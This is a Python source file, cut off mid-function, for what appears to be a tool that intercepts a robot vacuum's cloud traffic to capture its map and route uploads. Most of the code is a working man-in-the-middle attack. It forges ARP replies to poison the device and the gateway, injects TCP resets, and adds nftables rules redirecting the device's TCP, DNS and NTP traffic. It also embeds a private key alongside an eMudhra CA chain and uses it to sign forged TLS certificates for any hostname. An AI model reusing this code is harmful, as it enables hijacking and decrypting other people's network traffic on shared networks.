import argparse
import datetime
import errno
import fnmatch
import gzip
import ipaddress
import json
import os
import select
import shutil
import signal
import socket
import socketserver
import ssl
import struct
import subprocess
import tempfile
import threading
import time
import urllib.request
from pathlib import Path
from typing import Any

from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.x509.oid import ExtendedKeyUsageOID, NameOID

from app.protocol import decode_lay_bin, decode_rou_bin

SO_ORIGINAL_DST = 80
LINK_ERRORS = frozenset({errno.ENETDOWN, errno.ENXIO, errno.ENODEV, errno.ENOBUFS})
CA_MODE = "emudhra-v1"
DEFAULT_PINNED_PATTERNS = (
    "h2.iot-dns.com",
    "*.iot-dns.com",
    "m1-eu.lifeaiot.com",
    "*.lifeaiot.com",
)
TABLE_NAME = "local_vacuum_tap"

EMUDHRA_CHAIN_PEM = b"""
-----BEGIN PRIVATE KEY-----
MIG2AgEAMBAGByqGSM49AgEGBSuBBAAiBIGeMIGbAgEBBDAAAAAAAAAAAAAAAAAA
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAShZANiAAQTglHNUqyS
mMHIqtl3Mh3rl+cJvQtMoKylXcitUdz8nRWJoVl+OlEg4e/WMcY+GDXKyuKYaaYu
FjHoooGBq1ZhbcRdkYq8CfOrDmPPeSqk3O1zh743u6VpVJ8cArJw7Wc=
-----END PRIVATE KEY-----
-----BEGIN CERTIFICATE-----
MIIDaDCCAu6gAwIBAgIPKWkmwiejoVJjkrGUgqUEMAoGCCqGSM49BAMDMFYxCzAJ
BgNVBAYTAklOMSUwIwYDVQQKDBxlTXVkaHJhIFRlY2hub2xvZ2llcyBMaW1pdGVk
MSAwHgYDVQQDDBdlbVNpZ24gUm9vdCBUTFMgQ0EgLSBHMzAeFw0yNTA0MzAxNTM3
NDFaFw00MDA0MjgxODMwMDBaMEAxCzAJBgNVBAYTAlVTMRQwEgYDVQQKDAtlTXVk
aHJhIEluYzEbMBkGA1UEAwwSRU0gT1YgVExTIENBIC0gRzNDMHYwEAYHKoZIzj0C
AQYFK4EEACIDYgAEE4JRzVKskpjByKrZdzId65fnCb0LTKCspV3IrVHc/J0ViaFZ
fjpRIOHv1jHGPhg1ysrimGmmLhYx6KKBgatWYW3EXZGKvAnzqw5jz3kqpNztc4e+
N7ulaVSfHAKycO1no4IBljCCAZIwHwYDVR0jBBgwFoAU4TqrIXzx401UrtRyt/2L
WUIgkFQwHQYDVR0OBBYEFDTq6gzryQra+dDF4u2beMmHnhtsMB0GA1UdJQQWMBQG
CCsGAQUFBwMBBggrBgEFBQcDAjBdBgNVHSAEVjBUMDkGCysGAQQBg44hAQABMCow
KAYIKwYBBQUHAgEWHGh0dHA6Ly9yZXBvc2l0b3J5LmVtc2lnbi5jb20wDQYLKwYB
BAGDjiEBAm4wCAYGZ4EMAQICMHUGCCsGAQUFBwEBBGkwZzAkBggrBgEFBQcwAYYY
aHR0cDovL29jc3AtYy5lbXNpZ24uY29tMD8GCCsGAQUFBzAChjNodHRwOi8vcmVw
b3NpdG9yeS5lbXNpZ24uY29tL2NlcnRzL0VNT1ZUTFNDQUczQy5wN2MwNwYDVR0f
BDAwLjAsoCqgKIYmaHR0cDovL2NybC5lbXNpZ24uY29tLz9yb290dGxzY2FnMy5j
cmwwDgYDVR0PAQH/BAQDAgEGMBIGA1UdEwEB/wQIMAYBAf8CAQAwCgYIKoZIzj0E
AwMDaAAwZQIxAMSZt2xsPeumRdeSMSQ3CbzIZeQ/q7GDCWfeE1Pq+mhgA6gRM44c
NVF3xJ+wsxJk+wIwFJbaDMokD8Ei6eNOiA8yUMYvfzQyngmrhZQMdPCK1SewrR79
4rSb9vGqxZzelQth
-----END CERTIFICATE-----
-----BEGIN CERTIFICATE-----
MIIDdDCCAvmgAwIBAgIQAJYaPvsTWVdu0EAFtGhKWzAKBggqhkjOPQQDAzBrMQsw
CQYDVQQGEwJJTjETMBEGA1UECxMKZW1TaWduIFBLSTElMCMGA1UEChMcZU11ZGhy
YSBUZWNobm9sb2dpZXMgTGltaXRlZDEgMB4GA1UEAxMXZW1TaWduIEVDQyBSb290
IENBIC0gRzMwHhcNMjQwNzExMTU0MzM2WhcNMzkwNzA5MTgzMDAwWjBWMQswCQYD
VQQGEwJJTjElMCMGA1UECgwcZU11ZGhyYSBUZWNobm9sb2dpZXMgTGltaXRlZDEg
MB4GA1UEAwwXZW1TaWduIFJvb3QgVExTIENBIC0gRzMwdjAQBgcqhkjOPQIBBgUr
gQQAIgNiAARfD9w/q1cWxL6D9bMGH6CQ4u+gAV6GN9s+PwQx9Bl4hC+0iU8QOk8m
WO/RwXQy10DCSxT8vSIJClHKp+Ao4qJKdYeV0SwZ7LMQziyLfxIUOY6Grja/sQFw
LKYf8EdDXAyjggF1MIIBcTAfBgNVHSMEGDAWgBR8XQKEE9TMipuBzhccLikenEhj
QjAdBgNVHQ4EFgQU4TqrIXzx401UrtRyt/2LWUIgkFQwHQYDVR0lBBYwFAYIKwYB
BQUHAwEGCCsGAQUFBwMCMD0GA1UdIAQ2MDQwMgYEVR0gADAqMCgGCCsGAQUFBwIB
FhxodHRwOi8vcmVwb3NpdG9yeS5lbXNpZ24uY29tMHgGCCsGAQUFBwEBBGwwajAi
BggrBgEFBQcwAYYWaHR0cDovL29jc3AuZW1zaWduLmNvbTBEBggrBgEFBQcwAoY4
aHR0cDovL3JlcG9zaXRvcnkuZW1zaWduLmNvbS9jZXJ0cy9lbVNpZ25FQ0NSb290
Q0FHMy5jcnQwMwYDVR0fBCwwKjAooCagJIYiaHR0cDovL2NybC5lbXNpZ24uY29t
P1Jvb3RDQUczLmNybDAOBgNVHQ8BAf8EBAMCAQYwEgYDVR0TAQH/BAgwBgEB/wIB
ATAKBggqhkjOPQQDAwNpADBmAjEAt9CIpRGp46QHQYDUBnLKw+vvK0/h9vmilEAg
TroUl/anH4x2rXHqiCtBTBfgKDegAjEA8WpG1LTZdAIL0FSYqxXeREaeTSxEofM0
1jJH3jGvCXC79LU9UPJ2o3TU+UIj2gMV
-----END CERTIFICATE-----
-----BEGIN CERTIFICATE-----
MIIDzzCCAregAwIBAgIRAI1aSBGTnvRH13ERzdmEmukwDQYJKoZIhvcNAQELBQAw
ezELMAkGA1UEBhMCR0IxGzAZBgNVBAgMEkdyZWF0ZXIgTWFuY2hlc3RlcjEQMA4G
A1UEBwwHU2FsZm9yZDEaMBgGA1UECgwRQ29tb2RvIENBIExpbWl0ZWQxITAfBgNV
BAMMGEFBQSBDZXJ0aWZpY2F0ZSBTZXJ2aWNlczAeFw0yNTA1MTQwMDAwMDBaFw0y
ODEyMzEyMzU5NTlaMEAxCzAJBgNVBAYTAlVTMRQwEgYDVQQKDAtlTXVkaHJhIElu
YzEbMBkGA1UEAwwSRU0gT1YgVExTIENBIC0gRzNDMHYwEAYHKoZIzj0CAQYFK4EE
ACIDYgAEE4JRzVKskpjByKrZdzId65fnCb0LTKCspV3IrVHc/J0ViaFZfjpRIOHv
1jHGPhg1ysrimGmmLhYx6KKBgatWYW3EXZGKvAnzqw5jz3kqpNztc4e+N7ulaVSf
HAKycO1no4IBNTCCATEwHwYDVR0jBBgwFoAUoBEKIz6W8Qfs4q8p74Klf9AwpLQw
HQYDVR0OBBYEFDTq6gzryQra+dDF4u2beMmHnhtsMA4GA1UdDwEB/wQEAwIBBjAS
BgNVHRMBAf8ECDAGAQH/AgEAMB0GA1UdJQQWMBQGCCsGAQUFBwMBBggrBgEFBQcD
AjAxBgNVHSAEKjAoMAgGBmeBDAECAjANBgsrBgEEAYOOIQEAATANBgsrBgEEAYOO
IQECbjBDBgNVHR8EPDA6MDigNqA0hjJodHRwOi8vY3JsLmNvbW9kb2NhLmNvbS9B
QUFDZXJ0aWZpY2F0ZVNlcnZpY2VzLmNybDA0BggrBgEFBQcBAQQoMCYwJAYIKwYB
BQUHMAGGGGh0dHA6Ly9vY3NwLmNvbW9kb2NhLmNvbTANBgkqhkiG9w0BAQsFAAOC
AQEAHlbhZpjhkPEAQVhPHRtBDaHqiisVD20pQ1TUeSx3l62Qe7NQ0b7vWQy7DN0i
KOu7BGpP5EnIjvXbz9FhpfPJ4FhKEt3tQ51rqXz2oD8vRaryvExWPobDUz3j7HN6
OzBsVMIe3PD7AAkpky0x8zMSi/ep5R9OMzybmNptbtppyuB5ytgq+h7lQdRIP+CQ
TaJX3qTgfMqzntYre5GljmEB5hU2/rSn8zoSU2APkJidlZFpghtgbD4I2VRHZvCw
FFr/SrFM9pwrgbJNZ1MtyTSVgI5NlNb0aMfLR+/r6jJt3ROeY2yh2QQ2dx+Yqgdb
uL5ChFWOQU+ErSDnUq7yr+pjBQ==
-----END CERTIFICATE-----
"""

ECDSA_CIPHERS = frozenset(
    {
        0x1301,
        0x1302,
        0x1303,
        0xC006,
        0xC007,
        0xC008,
        0xC009,
        0xC00A,
        0xC023,
        0xC024,
        0xC02B,
        0xC02C,
        0xCCA9,
    }
)
RSA_CIPHERS = frozenset(
    {
        0x002F,
        0x0035,
        0x003C,
        0x003D,
        0x009C,
        0x009D,
        0x1301,
        0x1302,
        0x1303,
        0xC011,
        0xC012,
        0xC013,
        0xC014,
        0xC027,
        0xC028,
        0xC02F,
        0xC030,
        0xCCA8,
    }
)


def mac_to_bytes(mac: str) -> bytes:
    return bytes.fromhex(mac.replace(":", ""))


def checksum(data: bytes) -> int:
    if len(data) % 2:
        data += b"\x00"
    total = sum(struct.unpack("!" + "H" * (len(data) // 2), data))
    while total >> 16:
        total = (total & 0xFFFF) + (total >> 16)
    return (~total) & 0xFFFF


def arp_reply(
    sender_mac: bytes,
    sender_ip: str,
    target_mac: bytes,
    target_ip: str,
    eth_src: bytes | None = None,
) -> bytes:
    return (
        target_mac
        + (eth_src or sender_mac)
        + b"\x08\x06"
        + struct.pack("!HHBBH", 1, 0x0800, 6, 4, 2)
        + sender_mac
        + socket.inet_aton(sender_ip)
        + target_mac
        + socket.inet_aton(target_ip)
    )


def make_tcp_rst(
    local_mac: bytes,
    target_mac: bytes,
    src_ip_b: bytes,
    dst_ip_b: bytes,
    sport: int,
    dport: int,
    seq: int,
) -> bytes:
    tcp_hdr = struct.pack("!HHIIBBHHH", sport, dport, seq, 0, 0x50, 0x04, 0, 0, 0)
    pseudo = src_ip_b + dst_ip_b + struct.pack("!BBH", 0, 6, len(tcp_hdr))
    tcp_hdr = tcp_hdr[:16] + struct.pack("!H", checksum(pseudo + tcp_hdr)) + tcp_hdr[18:]
    ip_hdr = struct.pack(
        "!BBHHHBBH4s4s", 0x45, 0, 20 + len(tcp_hdr), 0, 0, 64, 6, 0, src_ip_b, dst_ip_b
    )
    ip_hdr = ip_hdr[:10] + struct.pack("!H", checksum(ip_hdr)) + ip_hdr[12:]
    return target_mac + local_mac + b"\x08\x00" + ip_hdr + tcp_hdr


def make_icmp_echo_reply(local_mac: bytes, target_mac: bytes, ip_pkt: bytes) -> bytes | None:
    if len(ip_pkt) < 28:
        return None
    ihl = (ip_pkt[0] & 0x0F) * 4
    if len(ip_pkt) < ihl + 8:
        return None
    src_b, dst_b = ip_pkt[12:16], ip_pkt[16:20]
    icmp = bytearray(ip_pkt[ihl:])
    if icmp[0] != 8:
        return None
    icmp[0] = 0
    icmp[2] = 0
    icmp[3] = 0
    icmp[2:4] = struct.pack("!H", checksum(bytes(icmp)))
    ip_hdr = struct.pack(
        "!BBHHHBBH4s4s", 0x45, 0, 20 + len(icmp), 0, 0, 64, 1, 0, dst_b, src_b
    )
    ip_hdr = ip_hdr[:10] + struct.pack("!H", checksum(ip_hdr)) + ip_hdr[12:]
    return target_mac + local_mac + b"\x08\x00" + ip_hdr + bytes(icmp)


def reassert_needed(
    frame: bytes,
    *,
    target_mac: bytes,
    gateway_ip_b: bytes,
    gateway_mac: bytes,
) -> bool:
    if len(frame) < 42 or frame[12:14] != b"\x08\x06":
        return False
    opcode = struct.unpack("!H", frame[20:22])[0]
    sender_mac, sender_ip, target_ip = frame[22:28], frame[28:32], frame[38:42]
    if sender_mac == target_mac and opcode == 1 and target_ip == gateway_ip_b:
        return True
    if sender_mac == gateway_mac and sender_ip == gateway_ip_b:
        return True
    return False


def build_nft_rules(
    *,
    table: str,
    interface: str,
    target_mac: str,
    target_ip: str,
    lan_cidr: str,
    local_ip: str,
    tcp_port: int,
    dns_port: int,
    ntp_port: int,
) -> str:
    return (
        f"table ip {table} {{\n"
        f"    chain prerouting {{\n"
        f"        type nat hook prerouting priority dstnat - 5; policy accept;\n"
        f'        iifname "{interface}" ether saddr {target_mac} ip saddr {target_ip} '
        f"ip daddr != {lan_cidr} tcp dport 1-65535 dnat to {local_ip}:{tcp_port}\n"
        f'        iifname "{interface}" ether saddr {target_mac} ip saddr {target_ip} '
        f"udp dport 53 dnat to {local_ip}:{dns_port}\n"
        f'        iifname "{interface}" ether saddr {target_mac} ip saddr {target_ip} '
        f"ip daddr != {lan_cidr} udp dport 123 dnat to {local_ip}:{ntp_port}\n"
        f"    }}\n"
        f"}}\n"
    )


def parse_tls_client_hello(data: bytes) -> dict[str, Any] | None:
    if len(data) < 43 or data[0] != 0x16 or data[5] != 0x01:
        return None
    try:
        version = f"{data[9]}.{data[10]}"
        pos = 43
        pos += 1 + data[pos]
        if pos + 2 > len(data):
            return None
        cs_len = struct.unpack("!H", data[pos : pos + 2])[0]
        pos += 2
        if pos + cs_len > len(data):
            return None
        ciphers = [
            struct.unpack("!H", data[pos + i : pos + i + 2])[0]
            for i in range(0, cs_len - 1, 2)
        ]
        pos += cs_len
        if pos + 1 > len(data):
            return None
        pos += 1 + data[pos]
        sni = None
        if pos + 2 <= len(data):
            ext_len = struct.unpack("!H", data[pos : pos + 2])[0]
            pos += 2
            end = min(len(data), pos + ext_len)
            while pos + 4 <= end:
                etype, elen = struct.unpack("!HH", data[pos : pos + 4])
                pos += 4
                if etype == 0 and pos + elen <= end:
                    q = pos + 2
                    while q + 3 <= pos + elen:
                        nt = data[q]
                        nl = struct.unpack("!H", data[q + 1 : q + 3])[0]
                        q += 3
                        if nt == 0 and q + nl <= pos + elen:
                            sni = data[q : q + nl].decode("ascii", "replace")
                        q += nl
                pos += elen
        return {
            "version": version,
            "sni": sni,
            "ciphers": ciphers,
            "supportsEcdsa": any(c in ECDSA_CIPHERS for c in ciphers),
            "supportsRsa": any(c in RSA_CIPHERS for c in ciphers),
        }
    except Exception:
        return None


def parse_dns_query(pkt: bytes) -> tuple[str, int]:
    if len(pkt) < 17:
        return "?", 0
    try:
        pos = 12
        labels = []
        while pos < len(pkt) and pkt[pos]:
            length = pkt[pos]
            if length > 63 or pos + 1 + length >= len(pkt):
                return "?", 0
            labels.append(pkt[pos + 1 : pos + 1 + length].decode("ascii", "replace"))
            pos += 1 + length
        qtype = struct.unpack("!H", pkt[pos + 1 : pos + 3])[0] if pos + 3 <= len(pkt) else 0
        return ".".join(labels), qtype
    except Exception:
        return "?", 0


def is_host_pinned(host: str | None, pinned_exact: set[str], patterns: tuple[str, ...] = DEFAULT_PINNED_PATTERNS) -> bool:
    if not host:
        return False
    h = host.lower().strip()
    if h in pinned_exact:
        return True
    return any(fnmatch.fnmatch(h, pat) for pat in patterns)


def _decode_chunked_body_with_len(raw: bytes) -> tuple[bytes, int] | None:
    out = bytearray()
    pos = 0
    while True:
        crlf = raw.find(b"\r\n", pos)
        if crlf < 0:
            return None
        size_token = raw[pos:crlf].split(b";", 1)[0].strip()
        try:
            size = int(size_token, 16)
        except ValueError:
            return None
        pos = crlf + 2
        if size == 0:
            trailer_end = raw.find(b"\r\n", pos)
            if trailer_end < 0:
                return None
            return bytes(out), trailer_end + 2
        if pos + size + 2 > len(raw):
            return None
        out.extend(raw[pos : pos + size])
        pos += size + 2


def consume_http_messages(buf: bytearray) -> list[dict[str, Any]]:
    messages: list[dict[str, Any]] = []
    pos = 0
    n = len(buf)
    while pos < n:
        sep = buf.find(b"\r\n\r\n", pos)
        if sep < 0:
            break
        head_bytes = bytes(buf[pos:sep])
        try:
            head_text = head_bytes.decode("latin1")
        except Exception:
            break
        lines = head_text.split("\r\n")
        if not lines:
            break
        first = lines[0]
        parts = first.split(" ", 2)
        if len(parts) < 2:
            break
        headers: dict[str, str] = {}
        for line in lines[1:]:
            if ":" in line:
                k, v = line.split(":", 1)
                headers[k.strip().lower()] = v.strip()
        body_start = sep + 4
        if "chunked" in headers.get("transfer-encoding", "").lower():
            chunked = _decode_chunked_body_with_len(bytes(buf[body_start:]))
            if chunked is None:
                break
            body, consumed = chunked
            pos = body_start + consumed
        elif "content-length" in headers:
            try:
                clen = int(headers["content-length"])
            except ValueError:
                break
            if body_start + clen > n:
                break
            body = bytes(buf[body_start : body_start + clen])
            pos = body_start + clen
        else:
            body = b""
            pos = body_start
        messages.append(
            {
                "firstLine": first,
                "method": parts[0],
                "target": parts[1],
                "headers": headers,
                "body": body,
            }
        )
    if pos > 0:
        del buf[:pos]
    return messages


def parse_http_messages(stream: bytes) -> list[dict[str, Any]]:
    return consume_http_messages(bytearray(stream))


def extract_map_payloads_from_messages(messages: list[dict[str, Any]]) -> list[tuple[str, bytes]]:
    found: list[tuple[str, bytes]] = []
    for msg in messages:
        body = msg["body"]
        if len(body) < 13:
            continue
        if msg["headers"].get("content-encoding", "").lower() == "gzip":
            try:
                body = gzip.decompress(body)
            except Exception:
                pass
        target = msg["target"]
        target_l = target.lower()
        candidates: list[tuple[str, bytes]] = []
        ct = msg["headers"].get("content-type", "")
        if "multipart/form-data" in ct.lower() and "boundary=" in ct:
            boundary = ct.split("boundary=", 1)[1].split(";", 1)[0].strip().strip('"').encode("latin1")
            for chunk in body.split(b"--" + boundary):
                psep = chunk.find(b"\r\n\r\n")
                if psep < 0:
                    continue
                phead = chunk[:psep].decode("latin1", "replace")
                pbody = chunk[psep + 4 :]
                if pbody.endswith(b"\r\n"):
                    pbody = pbody[:-2]
                fname = "upload.bin"
                for token in phead.split(";"):
                    token = token.strip()
                    if token.startswith("filename="):
                        fname = token.split("=", 1)[1].strip().strip('"')
                candidates.append((fname, pbody))
        else:
            base = Path(target.split("?", 1)[0]).name or "upload.bin"
            candidates.append((base, body))

        for name, blob in candidates:
            if len(blob) < 13:
                continue
            nl = name.lower()
            is_rou_hint = "rou" in nl or "path" in nl or "rou" in target_l
            is_lay_hint = "lay" in nl or "map" in nl or "lay" in target_l
            if is_rou_hint:
                try:
                    decoded = decode_rou_bin(blob)
                    if decoded.get("points") is not None:
                        found.append(("live_rou.bin", blob))
                        continue
                except Exception:
                    pass
            try:
                decoded = decode_lay_bin(blob)
                if 20 <= decoded["width"] <= 2048 and 20 <= decoded["height"] <= 2048 and decoded["floorAreaM2"] > 0.5:
                    found.append(("live_lay.bin", blob))
                    continue
            except Exception:
                pass
            if not is_lay_hint:
                try:
                    decoded = decode_rou_bin(blob)
                    if len(decoded.get("points") or []) >= 2:
                        found.append(("live_rou.bin", blob))
                        continue
                except Exception:
                    pass
    return found


def extract_map_payloads_from_http(stream: bytes) -> list[tuple[str, bytes]]:
    return extract_map_payloads_from_messages(parse_http_messages(stream))


class CertAuthority:
    def __init__(self, chain_pem: bytes = EMUDHRA_CHAIN_PEM) -> None:
        self._tmpdir = Path(tempfile.mkdtemp(prefix="vacuum_tap_tls_"))
        self._lock = threading.Lock()
        self._cache: dict[tuple[str, str, str], ssl.SSLContext] = {}
        self._ca_key = serialization.load_pem_private_key(chain_pem, None)
        certs = x509.load_pem_x509_certificates(chain_pem)
        if len(certs) < 3:
            raise ValueError("Expected eMudhra chain with at least 3 certificates")
        self._chains: dict[str, list[x509.Certificate]] = {
            "old": [certs[2], certs[0], certs[1]],
            "new": [certs[0], certs[1], certs[2]],
        }
        self._rsa_leaf_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)

    def build_pem_bundle(self, hostname: str, *, chain_order: str = "old", key_kind: str = "ec") -> bytes:
        host = (hostname or "upload.local").lower().strip()
        chain = self._chains[chain_order]
        issuer_cert = chain[0]
        leaf_key = self._ca_key if key_kind == "ec" else self._rsa_leaf_key
        now_utc = datetime.datetime.now(datetime.timezone.utc)
        builder = (
            x509.CertificateBuilder()
            .issuer_name(issuer_cert.subject)
            .public_key(leaf_key.public_key())
            .serial_number(x509.random_serial_number())
            .not_valid_before(now_utc - datetime.timedelta(days=2))
            .not_valid_after(now_utc + datetime.timedelta(days=365))
            .add_extension(x509.BasicConstraints(ca=False, path_length=None), critical=True)
            .add_extension(x509.ExtendedKeyUsage([ExtendedKeyUsageOID.SERVER_AUTH]), critical=False)
        )
        try:
            san: x509.GeneralName = x509.IPAddress(ipaddress.ip_address(host))
        except ValueError:
            san = x509.DNSName(host)
        valid_cn = len(host) < 64
        if valid_cn:
            builder = builder.subject_name(x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, host)]))
        else:
            builder = builder.subject_name(x509.Name([]))
        builder = builder.add_extension(x509.SubjectAlternativeName([san]), critical=not valid_cn)
        issuer_ski = issuer_cert.extensions.get_extension_for_class(x509.SubjectKeyIdentifier).value
        builder = builder.add_extension(
            x509.AuthorityKeyIdentifier.from_issuer_subject_key_identifier(issuer_ski),
            critical=False,
        )
        leaf_cert = builder.sign(self._ca_key, hashes.SHA256())
        key_pem = leaf_key.private_bytes(
            serialization.Encoding.PEM,
            serialization.PrivateFormat.PKCS8,
            serialization.NoEncryption(),
        )
        chain_pem = b"".join(c.public_bytes(serialization.Encoding.PEM) for c in chain)
        return key_pem + leaf_cert.public_bytes(serialization.Encoding.PEM) + chain_pem

    def context_for(self, hostname: str, *, chain_order: str = "old", key_kind: str = "ec") -> ssl.SSLContext:
        host = (hostname or "upload.local").lower().strip()
        cache_key = (host, chain_order, key_kind)
        with self._lock:
            if cache_key in self._cache:
                return self._cache[cache_key]
            pem = self.build_pem_bundle(host, chain_order=chain_order, key_kind=key_kind)
            safe = "".join(c if c.isalnum() else "_" for c in host)[:40]
            pem_file = self._tmpdir / f"{safe}_{chain_order}_{key_kind}.pem"
            pem_file.touch(mode=0o600)
            pem_file.write_bytes(pem)
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
            ctx.minimum_version = ssl.TLSVersion.TLSv1_2
            ctx.set_ciphers("DEFAULT:ALL:@SECLEVEL=0")
            ctx.load_cert_chain(str(pem_file))
            self._cache[cache_key] = ctx
            return ctx

    def cleanup(self) -> None:
        shutil.rmtree(self._tmpdir, ignore_errors=True)


def push_captured_binary(vacuum_api_url: str, filename: str, data: bytes) -> dict[str, Any]:
    boundary = f"----VacuumTap{int(time.time() * 1000)}"
    body = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="file"; filename="{filename}"\r\n'
        f"Content-Type: application/octet-stream\r\n\r\n"
    ).encode("utf-8") + data + f"\r\n--{boundary}--\r\n".encode("utf-8")
    req = urllib.request.Request(
        f"{vacuum_api_url.rstrip('/')}/api/upload/map",
        data=body,
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=10) as resp:
        return json.loads(resp.read().decode("utf-8"))


class RawLink:
    def __init__(self, interface: str) -> None:
        self.interface = interface
        self.sock: socket.socket | None = None
        self.down = False
        self._open()

    def _open(self) -> None:
        s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
        try:
            s.bind((self.interface, 0))
            s.settimeout(0.2)
        except BaseException:
            s.close()
            raise
        self.sock = s

    def _ready(self) -> bool:
        if self.sock is None:
            try:
                self._open()
                self.down = False
            except OSError as exc:
                if exc.errno not in LINK_ERRORS:
                    raise
                return False
        return True

    def send(self, frame: bytes) -> bool:
        if not self._ready() or self.sock is None:
            return False
        try:
            self.sock.send(frame)
            return True
        except OSError as exc:
            if exc.errno not in LINK_ERRORS:
                raise
            self.down = True
            self.close()
            return False

    def recv(self) -> bytes | None:
        if not self._ready() or self.sock is None:
            return None
        try:
            return self.sock.recv(65535)
        except socket.timeout:
            return None
        except OSError as exc:
            if exc.errno not in LINK_ERRORS:
                raise
            self.down = True
            self.close()
            return None

    def close(self) -> None:
        if self.sock is not None:
            self.sock.close()
            self.sock = None


class TapState:
    def __init__(self, status_path: Path, *, silly_mac: str, silly_ip: str, interface: str, gateway: str) -> None:
        self.status_path = status_path
        self._lock = threading.Lock()
        self.started_at = time.time()
        self.silly_mac = silly_mac
        self.silly_ip = silly_ip
        self.interface = interface
        self.gateway = gateway
        self.pinned_hosts: set[str] = set()
        self.mitm_hosts: set[str] = set()
        self.recent_dns: list[dict[str, Any]] = []
        self.recent_connections: list[dict[str, Any]] = []
        self.captured_files: list[dict[str, Any]] = []
        self._load_existing()

    def _load_existing(self) -> None:
        if not self.status_path.exists():
            return
        try:
            prev = json.loads(self.status_path.read_text())
            if prev.get("caMode") != CA_MODE:
                return
            for h in prev.get("pinnedHosts", []):
                if isinstance(h, str) and h:
                    self.pinned_hosts.add(h.lower())
        except Exception:
            pass

    def mark_pinned(self, host: str) -> None:
        with self._lock:
            self.pinned_hosts.add(host.lower())

    def mark_mitm(self, host: str) -> None:
        with self._lock:
            self.mitm_hosts.add(host.lower())

    def add_dns(self, qname: str, qtype: int) -> None:
        with self._lock:
            self.recent_dns.append({"ts": time.time(), "name": qname, "type": qtype})
            self.recent_dns = self.recent_dns[-30:]

    def add_conn(self, dst_ip: str, dst_port: int, sni: str | None, mode: str) -> None:
        with self._lock:
            self.recent_connections.append(
                {"ts": time.time(), "dst": f"{dst_ip}:{dst_port}", "sni": sni, "mode": mode}
            )
            self.recent_connections = self.recent_connections[-40:]

    def add_capture(self, filename: str, size: int, host: str, result: dict[str, Any]) -> None:
        with self._lock:
            self.captured_files.append(
                {
                    "ts": time.time(),
                    "file": filename,
                    "size": size,
                    "host": host,
                    "kind": result.get("kind"),
                }
            )
            self.captured_files = self.captured_files[-30:]

    def write(self, *, active: bool) -> None:
        with self._lock:
            payload = {
                "active": active,
                "caMode": CA_MODE,
                "pid": os.getpid(),
                "updatedAt": time.time(),
                "startedAt": self.started_at,
                "interface": self.interface,
                "gateway": self.gateway,
                "sillyMac": self.silly_mac,
                "sillyIp": self.silly_ip,
                "pinnedHosts": sorted(self.pinned_hosts),
                "mitmHosts": sorted(self.mitm_hosts),
                "recentDns": list(self.recent_dns[-15:]),
                "recentConnections": list(self.recent_connections[-20:]),
                "capturedFiles": list(self.captured_files[-15:]),
            }
        self.status_path.parent.mkdir(parents=True, exist_ok=True)
        tmp = self.status_path.with_suffix(".tmp")
        tmp.write_text(json.dumps(payload, indent=2))
        os.chmod(tmp, 0o644)
        tmp.replace(self.status_path)


def wait_for_interface_network(ipcmd: str, interface: str, gateway: str, timeout: float = 60.0) -> tuple[str, str, bytes]:
    deadline = time.monotonic() + timeout
    while True:
        try:
            addrs = json.loads(subprocess.check_output([ipcmd, "-j", "-4", "addr", "show", "dev", interface]))
            local_info = next(
                (a for item in addrs for a in item.get("addr_info", []) if a.get("family") == "inet"),
                None,
            )
            if local_info:
                local_ip = local_info["local"]
                lan_cidr = str(ipaddress.IPv4Network(f"{local_ip}/{local_info['prefixlen']}", strict=False))
                try:
                    urllib.request.urlopen(f"http://{gateway}/", timeout=2).close()
                except Exception:
                    pass
                neigh = json.loads(
                    subprocess.check_output([ipcmd, "-j", "neigh", "show", "to", gateway, "dev", interface])
                )
                gw_mac_str = next((n["lladdr"] for n in neigh if n.get("lladdr")), None)
                if gw_mac_str:
                    return local_ip, lan_cidr, mac_to_bytes(gw_mac_str)
        except Exception:
            pass
        if time.monotonic() >= deadline:
            raise RuntimeError(f"Interface {interface} or gateway {gateway} not ready after {timeout:.0f}s")
        time.sleep(1.0)


def resolve_target_ip(ipcmd: str, interface: str, target_mac: str, fallback_ip: str) -> str:
    try:
        neigh = json.loads(subprocess.check_output([ipcmd, "-j", "neigh", "show", "dev", interface]))
        for entry in neigh:
            if (entry.get("lladdr") or "").lower() == target_mac.lower() and entry.get("dst"):
                ipaddress.IPv4Address(entry["dst"])
                return entry["dst"]
    except Exception:
        pass
    return fallback_ip


def run_tap(args: argparse.Namespace) -> None:
    if os.geteuid() != 0:
        raise SystemExit("vacuum_tap must run as root (for AF_PACKET and nftables)")
    nft = shutil.which("nft")
    ipcmd = shutil.which("ip")
    if not nft or not ipcmd:
        raise SystemExit("nft and ip commands are required")

    stop = threading.Event()
    for sig in (signal.SIGINT, signal.SIGTERM):
        signal.signal(sig, lambda *_: stop.set())

    local_ip, lan_cidr, gw_mac = wait_for_interface_network(ipcmd, args.interface, args.gateway)
    local_mac = mac_to_bytes((Path("/sys/class/net") / args.interface / "address").read_text().strip())
    silly_mac = mac_to_bytes(args.silly_mac)
    silly_ip = resolve_target_ip(ipcmd, args.interface, args.silly_mac, args.silly_ip)
    gw_ip_b = socket.inet_aton(args.gateway)

    state = TapState(
        Path(args.status_file),
        silly_mac=args.silly_mac.lower(),
        silly_ip=silly_ip,
        interface=args.interface,
        gateway=args.gateway,
    )
    ca = CertAuthority()
    tracked_sports: set[int] = set()
    tracked_lock = threading.Lock()
    recent_digests: dict[str, float] = {}
    tls_profile_lock = threading.Lock()
    host_failed_profiles: dict[str, set[tuple[str, str]]] = {}
    host_good_profile: dict[str, tuple[str, str]] = {}

    def select_tls_profile(host_key: str, tls_info: dict[str, Any]) -> tuple[str, str] | None:
        with tls_profile_lock:
            good = host_good_profile.get(host_key)
            if good is not None:
                return good
            failed = host_failed_profiles.get(host_key, set())
            supports_ec = bool(tls_info.get("supportsEcdsa"))
            supports_rsa = bool(tls_info.get("supportsRsa"))
            candidates: list[tuple[str, str]] = []
            if supports_ec or not supports_rsa:
                candidates.extend([("old", "ec"), ("new", "ec")])
            if supports_rsa:
                candidates.extend([("old", "rsa"), ("new", "rsa")])
            for profile in candidates:
                if profile not in failed:
